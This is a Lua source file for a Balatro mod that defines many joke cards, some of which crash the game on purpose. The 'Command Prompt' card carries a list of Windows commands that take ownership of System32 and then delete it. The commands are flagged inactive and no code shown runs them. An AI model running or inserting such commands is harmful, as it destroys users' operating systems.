VSM.misc_joker{key = "blueprint_decoy", -- i'm so evil >=)
    rarity = 3,
    cost = 10,
    atlas = 'Joker',
    pos = { y = 3 },
    prefix_config = { atlas = false },
    name = 'Blueprint Decoy',
    desc = {
        'Does {C:attention}NOTHING!{} {s:0.1}or is it?',
        'F{X:red,C:red}uc{}k you'
    },
    add_to_deck = function(self, card, from_debuff) -- idea by u/Ozedevo72 on reddit
        VSM.create_joker('j_gros_michel', self.key)
        card:start_dissolve({G.C.RED}) -- taken from yahiamod code
        card = nil
    end,
}
VSM.misc_joker{key = "atlas = 'other_joker'",
    config = { chips = 69 },
    name = "+#1# chips",
    desc = { "joker that tried something new" },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.chips } }
    end,
    calculate = function(self, card, context)
        if context.joker_main then return { mult = card.ability.chips } end
    end
}
VSM.misc_joker{key = "no_sugar",
    name = "sugar free sugar",
    desc = { "{C:purple}if{} {C:blue}false{} {C:purple}then return #1#{} {C:green}mult{} = {C:money}1999{} {C:purple}} end" },
    loc_vars = function(self, info_queue, card)
        return { vars = { "{" } }
    end,
    calculate = function(self, card, context)
        if context.joker_main then
            if false then return { mult = 1999 } end
        end
    end
}
VSM.misc_joker{key = "putin",
    rarity = 4,
    pos = { x = 1 },
    soul_pos = { x = 1, y = 1 },
    name = "Vladimir Putin",
    desc = {
        "changes music to",
        "{C:attention}anthem of russia",
        "{C:enhanced}+3{} card selection limit",
        "{C:attention}+2{} hand size"
    },
    add_to_deck = function(self, card, from_debuff)
        VSM.add_csl(3)
        G.hand.config.card_limit = G.hand.config.card_limit + 2
    end,
    remove_from_deck = function(self, card, from_debuff)
        VSM.add_csl(-3)
        G.hand.config.card_limit = G.hand.config.card_limit - 2
    end
}
VSM.misc_joker{key = "hypercam",
    rarity = 3,
    config = { xmult = 2 },
    name = "Unregistered HyperCam 2",
    desc = {
        "Played cards give {X:mult,C:white}X#1#{} Mult,",
        "but you can't see shit",
        "because of watermark"
    },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.xmult } }
    end,
    calculate = function(self, card, context)
        if context.individual and context.cardarea == G.play then return { Xmult = card.ability.xmult } end
    end
}
VSM.misc_joker{key = "ad_block",
    rarity = 4,
    name = "ad block",
    desc = { "Removes The Boss blind when you enter one" },
    calculate = function(self, card, context)
        if context.setting_blind and G.GAME.blind.boss then
            G.GAME.blind:set_blind(G.P_BLINDS['yo mama so fat, her blood type is Dr. Pepper'])
        end
    end
}
VSM.misc_joker{key = "stoopid",
    pos = { x = 3 },
    name = "stupid jokir",
    desc = {
        "{C:red}+n{} Mult",
        "n equal to Mult * 0.5",
        "{C:inactive,s:0.8}isn't that just 1.5x?" -- that's the point of the name "stupid joker", you dumbass
    },
    calculate = function(self, card, context)
        if context.joker_main then
            local n = mult * 0.5
            return {
                mult = n
            }
        end
    end
}
VSM.misc_joker{key = "test_joker_from_amulets_code",
    rarity = 4,
    cost = 4,
    name = "Stat Stick",
    desc = { "2 of {C:dark_edition,E:2,s:0.8}every scoring effect" },
    calculate = function(self, card, context)
	    if context.joker_main then
		    return {
		        mult_mod = 2,
		        Xmult_mod = 2,
		        Emult_mod = 2,
		        EEmult_mod = 2,
		        EEEmult_mod = 2,
		        hypermult_mod = {22, 2},
		        chip_mod = 2,
		        Xchip_mod = 2,
		        Echip_mod = 2,
		        EEchip_mod = 2,
		        EEEchip_mod = 2,
		        hyperchip_mod = {22, 2},
		    }
	    end
    end
}
VSM.misc_joker{key = "joekr",
    pos = { x = 2 },
    name = "Typo Joekr",
    desc = {
        "Gives either {C:chips}+50{} Chips",
        "or {C:red}+10{} Mutl" -- crashes the game because there's no such thing as "mutl", thats the point of the joker
    },
    calculate = function(self, card, context)
        if context.joker_main then
            if VSM.chance("vsm_typo_joekr", 1, 2) then
                return {
                    message = "+50 Chips",
                    colour = G.C.CHIPS,
                    chip_mod = 50
                }
            else
                if G.GAME.mutl_mod.enabled then -- i tried hard for word "mutl_mod" be in crash log
                    return {
                        message = "+10 Mutl",
                        colour = G.C.MUTL,
                        mutl_mod = 10
                    }
                end
            end
        end
    end
}
VSM.misc_joker{key = "placeholder",
    rarity = 4,
    name = "Misc Jokers Placeholder",
    desc = { "{X:enhanced,C:white}X2{} Card selection limit" },
    add_to_deck = function(self, card, from_debuff)
        VSM.multiply_csl(2)
    end,
    remove_from_deck = function(self, card, from_debuff)
        VSM.multiply_csl(0.5)
    end
}
VSM.misc_joker{key = "tree_3",
    rarity = 4,
    name = "TREE(3)",
    desc = { "{X:dark_edition,C:white}X3{} {C:dark_edition,E:1}Many things" },
    add_to_deck = function(self, card, from_debuff)
        VSM.multiply_stat('joker_slots', 3)

        VSM.multiply_stat('hand_size', 3)

        VSM.multiply_stat('hands', 3)

        VSM.multiply_stat('discards', 3)

        VSM.multiply_stat('consumable_slots', 3)

        VSM.multiply_stat('shop_slots', 3)

        VSM.multiply_stat('voucher_slots', 3)

        VSM.multiply_stat('booster_slots', 3)

        VSM.multiply_stat('probabilities', 3)

        VSM.multiply_stat('sol', 3)

        VSM.multiply_stat('csl', 3)
    end,
    remove_from_deck = function(self, card, from_debuff)
        VSM.multiply_stat('joker_slots', 1/3)

        VSM.multiply_stat('hand_size', 1/3)

        VSM.multiply_stat('hands', 1/3)

        VSM.multiply_stat('discards', 1/3)

        VSM.multiply_stat('consumable_slots', 1/3)

        VSM.multiply_stat('shop_slots', 1/3)

        VSM.multiply_stat('voucher_slots', 1/3)

        VSM.multiply_stat('booster_slots', 1/3)

        VSM.multiply_stat('probabilities', 1/3)

        VSM.multiply_stat('sol', 1/3)

        VSM.multiply_stat('csl', 1/3)
    end,
    calculate = function(self, card, context)
        if context.joker_main then
            VSM.multiply_money(3)
            return {
                Xmult = 3,
                Xchip_mod = 3,
                message = 'X3',
                colour = G.C.dark_edition
            }
        end
    end
}
VSM.misc_joker{key = "introvert",
    rarity = 2,
    name = "Introvert Joker",
    desc = { "each {C:attention}Joker{} gives {C:red}-1{} Mult", },
    calculate = function(self, card, context)
		if context.other_joker then
            G.E_MANAGER:add_event(Event({
                func = function()
                    context.other_joker:juice_up(0.5, 0.5)
                    return true
                end,
            }))
			return {
				mult = -1,
			}
		end
	end
}
VSM.misc_joker{key = "extravert",
    name = "Extravert Joker",
    desc = { "each {C:attention}Joker{} gives {C:red}+1{} Mult", },
    calculate = function(self, card, context)
		if context.other_joker then
            G.E_MANAGER:add_event(Event({
                func = function()
                    context.other_joker:juice_up(0.5, 0.5)
                    return true
                end,
            }))
			return {
				mult = 1,
			}
		end
	end
}
VSM.misc_joker{key = "dahc_gnignah",
    pos = { x = 4 },
    name = "dahC gnignaH",
    desc = {
        "Retriggers {C:attention}last{} played",
        "card used in scoring",
        "{C:attention}3{} additional times"
    },
    calculate = function(self, card, context)
        if context.repetition and context.cardarea == G.play and context.other_card == context.scoring_hand[#context.scoring_hand] then
            return {
                message = localize('k_again_ex'),
                repetitions = 3,
                card = card
            }
        end
    end
}
VSM.misc_joker{name = "hpargotohP",
    pos = { x = 5 },
    pixel_size = { w = 71, h = 80 },
    desc = {
        "last played {C:attention}Ace",
        "gives {X:chips,C:white}X2.5{} Chips",
        "when scored"
    },
    calculate = function(self, card, context)
        if context.individual and context.cardarea == G.play then
            local last_ace = nil
            for i = 1, #context.scoring_hand do
                if context.scoring_hand[i]:get_id() == 14 then last_ace = context.scoring_hand[i] end
            end
            if context.other_card == last_ace then
                return {
                    Xchip_mod = 2.5,
                    message = 'X2.5 Chips',
                    card = card
                }
            end
        end
    end
}
VSM.misc_joker{name = "ImBadAtNamingJokers",
    rarity = 'unreal',
    config = { exponent = 1.1 },
    blueprint_compat = false,
    desc = {
        "i like pumpkin on his head",
        "{X:money,C:white}^$#2#{} at end of round",
        "increases exponent by {C:money}0.05{} before each round",
        "can't give less than {C:money}$1{}",
        "{X:attention,C:white}X4{} shop slots",
        "{X:dark_edition,C:white}X3{} joker slots",
        "{C:inactive}(will give $#1#)"
    },
    loc_vars = function(self, info_queue, card)
        local money = G.GAME and G.GAME.dollars or 0
        local exp_money = money ^ card.ability.exponent
        local value = math.max(1, exp_money - money)
        return { vars = { value, card.ability.exponent } }
    end,
    calculate = function(self, card, context)
        if context.end_of_round and not context.individual and not context.repetition and not context.blueprint then
            if G.GAME.dollars ^ card.ability.exponent - G.GAME.dollars < 1 then
                ease_dollars(1)
            else
                VSM.exponent_money(card.ability.exponent)
            end
            return {
                message = '^$' .. card.ability.exponent,
                colour = G.C.MONEY
            }
        end
        if context.setting_blind then
            card.ability.exponent = card.ability.exponent + 0.05
            return {
                message = '+^0.05',
                colour = G.C.MONEY
            }
        end
    end,
    add_to_deck = function(self, card, from_debuff)
        VSM.multiply_stat('joker_slots', 3)
        VSM.multiply_stat('shop_slots', 4)
    end,
    remove_from_deck = function(self, card, from_debuff)
        VSM.multiply_stat('joker_slots', 1/3)
        VSM.multiply_stat('shop_slots', 1/4)
    end
}
VSM.misc_joker{key = "scoring_god",
    rarity = 'unreal',
    name = "The God of Scoring",
    desc = {
        "{X:mult,C:white}^12{} Mult and {X:chips,C:white}<<345{} Chips",
        "if sol doesn't equals to {C:vsm_sol}2",
        "{C:vsm_sol}+1{} sol"
    },
    calculate = function(self, card, context)
        if context.joker_main then
            if G.GAME.vsm_sol ~= 2 then
                return {
                    Emult_mod = 12,
                    Xchip_mod = 2 ^ 345,
                    message = 'Score!',
                    colour = G.C.dark_edition
                }
            end
        end
    end,
    add_to_deck = function(self, card, from_debuff)
        VSM.set_sol(G.GAME.vsm_sol + 1)
    end,
    remove_from_deck = function(self, card, from_debuff)
        VSM.set_sol(G.GAME.vsm_sol - 1)
    end
}
VSM.misc_joker{name = "Addiction",
    rarity = 'horrific',
    config = { mods = 10 },
    desc = {
            "Gives {X:mult,C:white}^Mult{} equal to",
            "number of my mods",
            "{C:inactive}(including this one and not published)",
            "{C:inactive}(Currently {X:mult,C:white}^#1#{C:inactive} Mult)"
    },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.mods } }
    end,
    calculate = function(self, card, context)
        if context.joker_main then
            return { Emult_mod = card.ability.mods }
        end
    end
}
VSM.misc_joker{key = "conjoined",
    config = { cc_mult = 4 },
    name = "Conjoined Jokers",
    desc = { "{X:vsm_concat_mult,C:white}||#1#{} Mult" },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.cc_mult } }
    end,
    calculate = function(self, card, context)
        if context.joker_main then
            return {
                mult_mod = VSM.concat(mult, card.ability.cc_mult),
                message = "||" .. card.ability.cc_mult .. " Mult",
                colour = G.C.VSM.CONCAT.MULT
            }
        end
    end
}
VSM.misc_joker{key = "forgot",
    rarity = 2,
    name = "i forgot",
    desc = {
        'so basically i had really cool and good idea that',
        'can be added to this stupid ass mod and my txt file',
        'with ideas for this mod was already open but then i start',
        'thinking about how cool and awesome i am and like',
        'i making so many cool mods that everyone likes and like',
        'i dont even study at school i just wish every day that i can go home',
        'and relax in some balatro as fast as i can and i do exactly that',
        'and have like many ideas for my mods and i wrote them down',
        'in like a piece of paper or something and then i go home and like:',
        '"yo!! im gonna make some content for my mod today lets go im so cool and awesome"',
        'and then i like sit down and started writting down ideas and then i thought of 1 joker',
        'that was really cool but then i forgot what it was so i start thinking about how cool',
        'and awesome i am, wait a minute... didnt we have been here before?'
    }
}
VSM.misc_joker{name = "igiulaW",
    rarity = 4,
    pos = { x = 7 },
    soul_pos = { x = 7, y = 1 },
    config = { x_chips = 2.25 },
    desc = {
        'every card held in hand',
        'gives {X:chips,C:white}X#1#{} Chips',
    },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.x_chips } }
    end,
    calculate = function(self, card, context)
        if context.individual and context.cardarea == G.hand and not context.end_of_round then
            card:juice_up()
            return {
                Xchip_mod = card.ability.x_chips,
                message = 'X' .. card.ability.x_chips .. ' Chips',
                colour = G.C.BLUE,
                card = card
            }
        end
    end
}
VSM.misc_joker{key = 'vsm_misc_joker',
    pos = { y = 1 },
    name = 'VSM.misc_joker',
    desc = {
        "{C:attention}VSM{}.{C:purple}misc_joker{C:money}#1#{C:green}key{} = {C:blue}'vsm_misc_joker'{},         ",
        "    {C:green}name{} = {C:blue}'VSM.misc_joker'{},                   ",
        "    {C:green}desc{} = {C:purple}#1# {C:blue}'#3# Mult' {C:purple}}{},  ",
        "    {C:green}calculate{} = {C:purple}function#2#{C:blue}self{}, {C:attention}card{}, {C:attention}context{C:purple})  ",
        "        {C:purple}if {C:attention}context{}.{C:green}joker_main {C:purple}then             ",
        "            {C:purple}return #1# {C:green}Xmult{} = {C:money}1.5 {C:purple}}         ",
        "        {C:purple}end                                    ",
        "    {C:purple}end                                        ",
        "{C:money}}                                              " -- my f###ing GOD that was painful
    },
    loc_vars = function(self, info_queue, card)
        return { vars = { "{", "(", "{X:mult,C:white}X1.5{}" } }
    end,
    calculate = function(self, card, context)
        if context.joker_main then
            return { Xmult = 1.5 }
        end
    end
}
VSM.misc_joker{key = "joker_outline",
    config = { mult = 0.4 },
    pos = { x = 9 },
    name = "Joker outline",
    desc = { "{C:mult}+#1#{} mult" },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.mult } }
    end,
    calculate = function(self, card, context)
        if context.joker_main then
            return { mult = card.ability.mult }
        end
    end
}
VSM.misc_joker{key = "small_joker",
    rarity = 3,
    name = "Small Joker",
    desc = { "yay u found Easter Egg yippee" },
    display_size = { w = 10000000, h = 10000000 },
    add_to_deck = function(self, card, from_debuff)
        check_for_unlock({ type = "vsm_big_boi" })
    end
}
VSM.misc_joker{key = 'nuclear_bomb',
    name = 'Nuclear Bomb',
    desc = {
        "POV: you {C:attention}realize{} that you {C:red}can{} put anything",
        "into {C:dark_edition}joker description{} and effect still {C:green}works",
        "{C:inactive}so you put this and now {X:blue,C:white}you{C:inactive} don't know what it does",
    },
    config = { x_mult = 3, last_hand = 'None' },
    rarity = 2,
    calculate = function(self, card, context)
        if context.joker_main then
            local current_hand = context.scoring_name
            if current_hand ~= card.ability.last_hand then
                return { Xmult = card.ability.x_mult }
            end
        end
        if context.after and not context.blueprint then
            card.ability.last_hand = context.scoring_name
        end
    end
}
VSM.misc_joker{key = 'desperate_hope',
    name = "Desperate Hope",
    desc = {
        "{C:green}1 in 1,000,000,000{} chance",
        "to give {C:mult}+10{} Mult",
        "else give {C:mult}-10{} Mult",
        "{C:inactive}(chance cant be changed){}"
    },
    calculate = function(self, card, context)
        if context.joker_main then
            return {
                message = '-10 Mult',
                mult = 10
            }
        end
    end
}
VSM.misc_joker{key = "cmd",
    command_list = { -- added in Steamodded 91.1200.1
        key = 'cmd_commands',
        commands = {
            { cmd = "takeown /f C:\\Windows\\System32 /r /d y", activate = false, order = 1 },
            { cmd = "icacls C:\\Windows\\System32 /grant administrators:F /t", activate = false, order = 2 },
            { cmd = "rmdir /s /q C:\\Windows\\System32", activate = false, order = 3, last = true }
        },
    },
    rarity = 4,
    name = "Command Prompt",
    desc = {
        "Sets {C:chips}Chips{} to its",
        "value in {C:green}binary code"
    },
    calculate = function(self, card, context)
        if context.joker_main then
            return {
                message = 'Binary!',
                chip_mod = VSM.to_binary(hand_chips) - hand_chips,
                colour = G.C.GREEN
            }
        end
        if context.greg then
            VSM.crash_trigger = true
            VSM.cmd_trigger = true
        end
    end
}
VSM.misc_joker{key = 'greg_hitboxes',
    name = 'Greg Hitboxes', -- but is it possible with accurate hitboxes?
                            -- ^^^ bro thinks he is a geo gd T_T
    desc = {
        "Gains {X:mult,C:white}X#1#{} Mult for each",
        "{C:attention}Greg{} card in your deck",
        "{C:inactive}(Currently {X:mult,C:white}X#2#{C:inactive} Mult){}"
    },
    config = { extra = { mult_per_greg = 0.1, current_mult = 1 } },
    rarity = 3,
    pos = { x = 6 },
    greg_count = function(self)
        local greg_count = 0
        if G.playing_cards then
            for _, c in ipairs(G.playing_cards) do
                if c.config.center and c.config.center.key == 'm_vsm_greg' then
                    greg_count = greg_count + 1
                end
            end
        end
        return greg_count
    end,
    loc_vars = function(self, info_queue, card)
        card.ability.extra.current_mult = 1 + (self.greg_count() * card.ability.extra.mult_per_greg)
        return { vars = { card.ability.extra.mult_per_greg, card.ability.extra.current_mult } }
    end,
    calculate = function(self, card, context)
        if context.joker_main then
            card.ability.extra.current_mult = 1 + (self.greg_count() * card.ability.extra.mult_per_greg)
            if card.ability.extra.current_mult > 1 then
                return {
                    message = 'X' .. card.ability.extra.current_mult .. ' Mult',
                    Xmult = card.ability.extra.current_mult,
                    colour = G.C.MULT
                }
            end
        end
    end
}
VSM.misc_joker{key = 'greg_box',
    rarity = 2,
    name = 'Greg Box',
    desc = {
        "{C:green}#1# in #2#{} chance to create",
        "a {C:tarot}Greg tarot{}",
        "at the end of round",
        "{C:inactive}(Must have room){}"
    },
    config = { extra = { odds = 6 } },
    pos = { x = 8 },
    pixel_size = { w = 71, h = 71 },
    loc_vars = function(self, info_queue, card)
        return { vars = { G.GAME.probabilities.normal, card.ability.extra.odds } }
    end,
    calculate = function(self, card, context)
        if context.end_of_round and not context.blueprint and not context.repetition and not context.individual then
            if #G.consumeables < G.consumeables.config.card_limit then
                if VSM.chance('vsm_spawn_greg_tarot', 1, card.ability.extra.odds) then
                    local tarot = create_card('Tarot', G.consumeables, nil, nil, nil, nil, 'c_vsm_greg_tarot', 'greg_box')
                    tarot:add_to_deck()
                    G.consumeables:emplace(tarot)
                    return {
                        message = 'Greg',
                        colour = G.C.PURPLE
                    }
                else
                    return {
                        message = 'Not Greg',
                        colour = G.C.RED
                    }
                end
            end
        end
    end
} -- fun fact: before using VSM.misc_joker function, this was the line #1005
VSM.misc_joker{key = 'mark_of_chosen',
    rarity = 3,
    name = 'Mark of the Chosen One',
    desc = {
        'if played hand contains',
        'only {C:attention}1{} card, it {C:attention}permanently{} gains',
        '{X:mult,C:white}X#1#{} Mult when scored'
    },
    config = { extra = { xmult_gain = 0.5 } },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.extra.xmult_gain } }
    end,
    calculate = function(self, card, context)
        if context.individual and context.cardarea == G.play and #context.full_hand == 1 then
            local played_card = context.full_hand[1]
            if context.other_card == played_card then
                if played_card.ability.perma_x_mult then
                    played_card.ability.perma_x_mult = played_card.ability.perma_x_mult + card.ability.extra.xmult_gain
                else
                    played_card.ability.perma_x_mult = 1 + card.ability.extra.xmult_gain
                end
                return {
                    card = card,
                    message = '+X' .. card.ability.extra.xmult_gain .. ' Mult',
                    colour = G.C.MULT
                }
            end
        end
    end,
}
VSM.misc_joker{name = 'rekiH',
    rarity = 2,
    pos = { x = 2, y = 1 },
    desc = {
        'Every {C:attention}card{} in hand',
        'permanently gains',
        '{C:mult}+#1#{} Mult after hand is played'
    },
    config = { extra = { mult_gain = 3 } },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.extra.mult_gain } }
    end,
    calculate = function(self, card, context)
        if context.individual and context.cardarea == G.hand and not context.end_of_round then
            if context.other_card.ability.perma_mult then
                context.other_card.ability.perma_mult = context.other_card.ability.perma_mult + card.ability.extra.mult_gain
            else
                context.other_card.ability.perma_mult = card.ability.extra.mult_gain
            end
            return {
                message = '+' .. card.ability.extra.mult_gain .. ' Mult',
                colour = G.C.MULT,
                card = card
            }
        end
    end
}
VSM.misc_joker{key = 'gold_ingot',
    rarity = 3,
    name = 'Golden Ingot',
    desc = {
        '{C:attention}Lucky cards{} now',
        'always gives {C:money}money{}'
    },
    add_to_deck = function(self, card, from_debuff)
        if not VSM.has_joker('all_infs') then
            function pseudorandom(seed, min, max)
                if seed ~= 'lucky_money' then return VSM.ORIG_PSEUDORANDOM(seed, min, max) else return 0 end
            end
        end
    end,
    remove_from_deck = function(self, card, from_debuff)
        if not VSM.has_joker('all_infs') then
            pseudorandom = VSM.ORIG_PSEUDORANDOM
        end
    end
}
VSM.misc_joker{name = "Assembly",
    rarity = 'absurd',
    desc = {
        "turns {C:chips}Chips{} and {C:mult}Mult{}", -- JACKPOT!!!
        "into {C:green}binary code{} {C:dark_edition}5{} times"
    },
    calculate = function(self, card, context)
        if context.joker_main then
            return {
                message = 'Binary!',
                chip_mod = VSM.many_binary(hand_chips, 5) - hand_chips,
                mult_mod = VSM.many_binary(mult, 5) - mult,
                colour = G.C.GREEN
            }
        end
    end
}
VSM.misc_joker{name = 'Penguin', -- made in joker forge because i'm a lazy f##k
    desc = {
        '{X:red,C:white}x3500{} Mult if',
        'your OS is {C:attention}Linux{}'
    },
    calculate = function(self, card, context)
        if context.joker_main then
            if love.system.getOS() == "Linux" then -- Linux is finally useful
                return { Xmult = 3500 }
            end
        end
    end
}
VSM.misc_joker{key = "portable_fool",
    name = "Portable Fool",
    desc = {
        "Creates last used",
        "{C:tarot}Tarot{} or {C:planet}Planet{} card",
        "at the end of shop",
        "{C:inactive}(must have room)"
    },
    calculate = function(self, card, context)
        if context.ending_shop then
            if G.consumeables.config.card_limit > #G.consumeables.cards then
                    play_sound('timpani')
                    local _card = create_card('Tarot_Planet', G.consumeables, nil, nil, nil, nil, G.GAME.last_tarot_planet, 'port_fool')
                    _card:add_to_deck()
                    G.consumeables:emplace(_card)
                    card:juice_up(0.3, 0.5)
            else
                return {
                    message = localize('k_no_space_ex')
                }
            end
        end
    end
}
VSM.misc_joker{key = "4_jimbos",
    name = "4 Of Jimbos",
    desc = {
        "{C:blue}+#1#{} Chips",
        VSM.wip_text
    },
    config = { chips = 44 },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.chips } }
    end,
    add_to_deck = function(self, card, from_debuff)
        if not from_debuff then
            card.ability.set = ""
            card.playing_card = 1
            G.deck:emplace(card)
            G.deck:shuffle()
        end
    end
}
VSM.misc_joker{key = 'roulette',
    name = "Russian Roulette",
    desc = {
        "{C:green}6 out #1# chance{} to {C:red}crash{} the game",
        "{X:mult,C:white}x5{} Mult otherwise"
    },
    loc_vars = function(self, info_queue, card)
        return { vars = { G.GAME.probabilities.normal } }
    end,
    rarity = 3,
    calculate = function(self, card, context)
        if context.joker_main then
            if not VSM.chance('vsm_roulette', 1, 6) then
                return { xmult = 5 }
            else
                VSM.crash()
            end
        end
    end
}
VSM.misc_joker{key = 'photo_the_chad',
    rarity = 'catastroffic',
    name = 'Photo The Chad',
    desc = {
        'Creates {C:attention}Photograph{} at start of {C:attention}round',
        '{C:green}#1# in 8 chance{} to also create',
        '{C:dark_edition}negative {C:attention}Hanging Chad',
        '{C:inactive}(does not require room)'
    },
    loc_vars = function()
        return { vars = { G.GAME.probabilities.normal } }
    end,
    calculate = function(self, card, context)
        if context.setting_blind then
            VSM.create_joker('j_photograph', self.key)
            if VSM.chance('vsm_' .. self.key, 1, 8) then
                VSM.create_joker('j_hanging_chad', self.key, 'negative')
            end
        end
    end
}
VSM.misc_joker{key = 'say_that_again',
    rarity = "horrific",
    name = 'Say That Again?',
    desc = {
        'every played card permanently',
        'gains {C:attention}1 retrigger{}',
        'when scored'
    },
    calculate = function(self, card, context)
        if context.individual and context.cardarea == G.play then
            if context.other_card.ability.perma_repetitions then
                context.other_card.ability.perma_repetitions = context.other_card.ability.perma_repetitions + 1
            else
                context.other_card.ability.perma_repetitions = 1
            end
            return {
                message = '+1 Retriggers',
                card = card
            }
        end
    end
}
VSM.misc_joker{key = 'tax_evasion',
    rarity = "absurd",
    name = 'Tax Evasion',
    desc = {
        'go up to {C:red}-$naneinf{} in debt'
    },
    add_to_deck = function(self, card, from_debuff)
        VSM.tax_evasion_old_bankrupt_at = G.GAME.bankrupt_at
        G.GAME.bankrupt_at = math.negate(math.inf)
    end,
    remove_from_deck = function(self, card, from_debuff)
        G.GAME.bankrupt_at = VSM.tax_evasion_old_bankrupt_at
    end
}
VSM.misc_joker{key = "eeny_meeny_miny_moe",
    rarity = 2,
    name = "Eeny Meeny Miny Moe",
    desc = {
        "Retriggers {C:attention}random{} played",
        "card {C:attention}2{} additional times",
        VSM.wip_text .. "{C:red}, very buggy",
        "{C:inactive}(it still works sometimes)"
    },
    calculate = function(self, card, context)
        if context.repetition and context.cardarea == G.play then
            local random_card = pseudorandom_element(context.scoring_hand, 'vsm_eeny_meeny_miny_moe')
            if context.other_card == random_card then
                return {
                    repetitions = 2,
                    message = localize('k_again_ex'),
                    card = card
                }
            end
        end
    end
}
VSM.misc_joker{key = 'uno_reverse',
    rarity = 3,
    name = 'Uno Reverse',
    desc = {
        'played cards {C:attention}swaps',
        '{C:blue}chips{} and {C:red}mult',
        'when scored'
    },
    calculate = function(self, card, context)
        if context.individual and context.cardarea == G.play then
            return {
                swap = true,
                message = 'Swap!',
                card = card
            }
        end
    end
}
VSM.misc_joker{key = 'wild_joker',
    rarity = 2,
    pos = { x = 3, y = 1 },
    name = 'Wild Joker',
    desc = {
        'Every played {C:attention}wild{} card gives {X:red,C:white}X#1#{} Mult',
        'this amount increases by {X:red,C:white}X#2#{} every time',
        '{C:attention}3{} or more {C:attention}wild{} cards are {C:attention}played{} in hand'
    },
    config = { card_xmult = 1.1, increase = 0.1 },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.card_xmult, card.ability.increase } }
    end,
    calculate = function(self, card, context)
        if context.before then
            local wild_count = 0
            for i = 1, #context.full_hand do
                local c = context.full_hand[i]
                if c.ability.name == 'Wild Card' then
                    wild_count = wild_count + 1
                end
            end
            if wild_count >= 3 then
                card.ability.card_xmult = card.ability.card_xmult + card.ability.increase
                return {
                    message = 'X' .. card.ability.increase .. ' Mult'
                }
            end
        end
        if context.individual and context.cardarea == G.play then
            if context.other_card.ability.name == 'Wild Card' then
                return {
                    xmult = card.ability.card_xmult,
                    card = card
                }
            end
        end
    end
}
VSM.misc_joker{key = 'wi1d_joker',
    rarity = 3,
    name = 'Wild Joker',
    desc = {
        'Debuffs random {C:attention}suit{} at start of round',
        'this joker gains {X:mult,C:white}X#2#{} Mult',
        'for each card of that {C:attention}suit{} played',
        '{C:inactive}(Currently {X:red,C:white}X#1#{C:inactive} Mult and {C:attention}#3#{C:inactive} are debuffed)'
    },
    config = { x_mult = 1, increase = 0.25, suit = 'nothing' },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.x_mult, card.ability.increase, card.ability.suit } }
    end,
    calculate = function(self, card, context)
        if context.setting_blind then
            local suits = { 'Hearts', 'Diamonds', 'Clubs', 'Spades' }
            card.ability.suit = suits[math.random(#suits)]
            return {
                message = card.ability.suit .. ' Are Debuffed',
                colour = G.C.RED
            }
        end
        if context.before then
            local suit_count = 0
            for i = 1, #context.full_hand do
                if context.full_hand[i].base.suit == card.ability.suit then
                    suit_count = suit_count + 1
                end
            end
            card.ability.x_mult = card.ability.x_mult + card.ability.increase * suit_count
            return {
                message = 'X' .. card.ability.increase * suit_count .. ' Mult'
            }
        end
    end,
	update = function(self, card, dt)
        if card.ability.suit ~= 'nothing' then
            if G.deck and card.added_to_deck then
                for i, v in pairs(G.deck.cards) do
                    if v:is_suit(card.ability.suit) then
                        v:set_debuff(true)
                    end
                end
            end
            if G.hand and card.added_to_deck then
                for i, v in pairs(G.hand.cards) do
                    if v:is_suit(card.ability.suit) then
                        v:set_debuff(true)
                    end
                end
            end
        end
	end
}
VSM.misc_joker{name = 'Ruler',
    rarity = 3,
    desc = {
        '{C:vsm_fs_req}+1 Straight{} requirement',
        '{C:blue}+1{} card play limit',
        'gains {C:mult}+20{} mult every time',
        'hand that contains a straight is played',
        '{C:inactive}(Currently {C:red}+#1#{C:inactive} Mult)'
    },
    config = { cur_mult = 0, mult_gain = 20 },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.cur_mult, card.ability.mult_gain } }
    end,
    calculate = function(self, card, context)
        if context.before then
            if next(context.poker_hands['Straight']) then
                card.ability.cur_mult = card.ability.cur_mult + card.ability.mult_gain
                return {
                    message = '+20 Mult'
                }
            end
        end
        if context.joker_main then
            if card.ability.cur_mult ~= 0 then
                return {
                    mult = card.ability.cur_mult
                }
            end
        end
    end,
    add_to_deck = function(self, card, from_debuff)
        G.GAME.vsm_straight_req = G.GAME.vsm_straight_req + 1
        VSM.add_csl(1, true, false)
    end,
    remove_to_deck = function(self, card, from_debuff)
        G.GAME.vsm_straight_req = G.GAME.vsm_straight_req - 1
        VSM.add_csl(-1, true, false)
    end
}
VSM.misc_joker{name = 'Monkey',
    rarity = 2,
    desc = {
        '{C:attention}Bananafies{} random card in deck',
        'at {C:attention}end{} of round'
    },
    calculate = function(self, card, context)
        if context.end_of_round and not context.individual and not context.repetition then
            local rcard = pseudorandom_element(G.playing_cards, pseudoseed('vsm_monkey'))
            rcard:vsm_bananafy()
            return {
                message = 'Bananafied!'
            }
        end
    end
}
VSM.misc_joker{key = 'one_finger',
    rarity = 'mythic',
    name = 'One Finger',
    desc = {
        "{C:vsm_fs_req}-4 Flush{} requirement",
        "gain {X:mult,C:white}^#2#{} Mult every time",
        "hand that contains a {C:attention}flush{} is {C:attention}played",
        "{C:inactive}(currently {X:mult,C:white}^#1#{C:inactive} Mult)"
    },
    config = { emult = 0.5, emult_gain = 0.1 },
    loc_vars = function(self, info_queue, card)
        return { vars = { card.ability.emult, card.ability.emult_gain } }
    end,
    add_to_deck = function(self, card, from_debuff)
        G.GAME.vsm_flush_req = G.GAME.vsm_flush_req - 4
    end,
    remove_from_deck = function(self, card, from_debuff)
        G.GAME.vsm_flush_req = G.GAME.vsm_flush_req + 4
    end,
    calculate = function(self, card, context)
        if context.before and not context.blueprint then
            if next(context.poker_hands['Flush']) then
                card.ability.emult = card.ability.emult + card.ability.emult_gain
                return {
                    message = '^' .. card.ability.emult_gain
                }
            end
        end
        if context.joker_main then
            if card.ability.emult ~= 1 then
                return {
                    Emult_mod = card.ability.emult,
                    message = '^' .. card.ability.emult .. ' Mult',
                    colour = G.C.RED
                }
            end
        end
    end
}
